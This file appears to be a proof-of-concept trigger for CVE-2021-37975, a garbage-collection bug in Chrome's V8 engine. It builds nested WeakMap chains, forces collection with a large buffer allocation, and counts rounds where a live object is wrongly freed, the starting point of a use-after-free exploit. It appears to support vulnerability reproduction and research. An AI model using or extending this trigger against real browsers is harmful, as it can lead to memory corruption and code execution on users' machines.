// CVE-2021-37975: the Project Zero RCA's own driver chain (the "The Code"
// snippet), not the ssaroussi playground. Differences:
//  - gc trigger is new ArrayBuffer(0x10000000) (256 MB; 2 GB RangeErrors here)
//  - loop is deferred via setTimeout so page load completes
//  - success = map1.get(map8.get(k8)) === undefined (the ephemeron bug
//    collects a live object), otherwise the chain resolves.
var print = (typeof print === 'function') ? print : function (m) { };
window.onerror = function (m) { print('P0 ERR ' + m); return false; };

var initKey = { init: 1 };
var level = 4;
var map1 = new WeakMap();

function hideWeakMap(map, level, initKey) {
  let prevMap = map;
  let prevKey = initKey;
  for (let i = 0; i < level; i++) {
    let thisMap = new WeakMap();
    prevMap.set(prevKey, thisMap);
    let thisKey = { 'h': i };
    thisMap.set(prevKey, thisKey);
    prevMap = thisMap;
    prevKey = thisKey;
    if (i == level - 1) {
      let retMap = new WeakMap();
      map.set(thisKey, retMap);
      return thisKey;
    }
  }
}
function getHiddenKey(map, level, initKey) {
  let prevMap = map;
  let prevKey = initKey;
  for (let i = 0; i < level; i++) {
    let thisMap = prevMap.get(prevKey);
    let thisKey = thisMap.get(prevKey);
    prevMap = thisMap;
    prevKey = thisKey;
    if (i == level - 1) return thisKey;
  }
}
function setUpWeakMap(map) {
  let hk = hideWeakMap(map, level, initKey);
  let hiddenMap = map.get(hk);
  let map7 = new WeakMap();
  let map8 = new WeakMap();
  let k5 = { k5: 1 };
  let map5 = new WeakMap();
  let k7 = { k7: 1 };
  let k9 = { k9: 1 };
  let k8 = { k8: 1 };
  let v9 = {};
  map.set(k7, map7);
  map.set(k9, v9);
  hiddenMap.set(k5, map5);
  hiddenMap.set(hk, k5);
  map5.set(hk, k7);
  map7.set(k8, map8);
  map7.set(k7, k8);
  map8.set(k8, k9);
}

var rounds = 0, hits = 0, misses = 0, errs = 0;
function main() {
  rounds++;
  try {
    setUpWeakMap(map1);
    try { new ArrayBuffer(0x10000000); } catch (e) { /* RangeError is fine */ }
    let hiddenKey = getHiddenKey(map1, level, initKey);
    let hiddenMap = map1.get(hiddenKey);
    let k7 = hiddenMap.get(hiddenMap.get(hiddenKey)).get(hiddenKey);
    let k8 = map1.get(k7).get(k7);
    let map8 = map1.get(k7).get(k8);
    var res = map1.get(map8.get(k8));
    if (res === undefined) {
      hits++;
      print('P0 HIT round ' + rounds + ' hits=' + hits);
    } else {
      misses++;
    }
  } catch (err) { errs++; }
  if (rounds % 100 === 0) print('P0 progress rounds=' + rounds + ' hits=' + hits + ' misses=' + misses + ' errs=' + errs);
  return rounds < 4000;
}

setTimeout(function () {
  while (true) { if (!main()) break; }
  print('P0 done rounds=' + rounds + ' hits=' + hits + ' misses=' + misses + ' errs=' + errs);
}, 500);
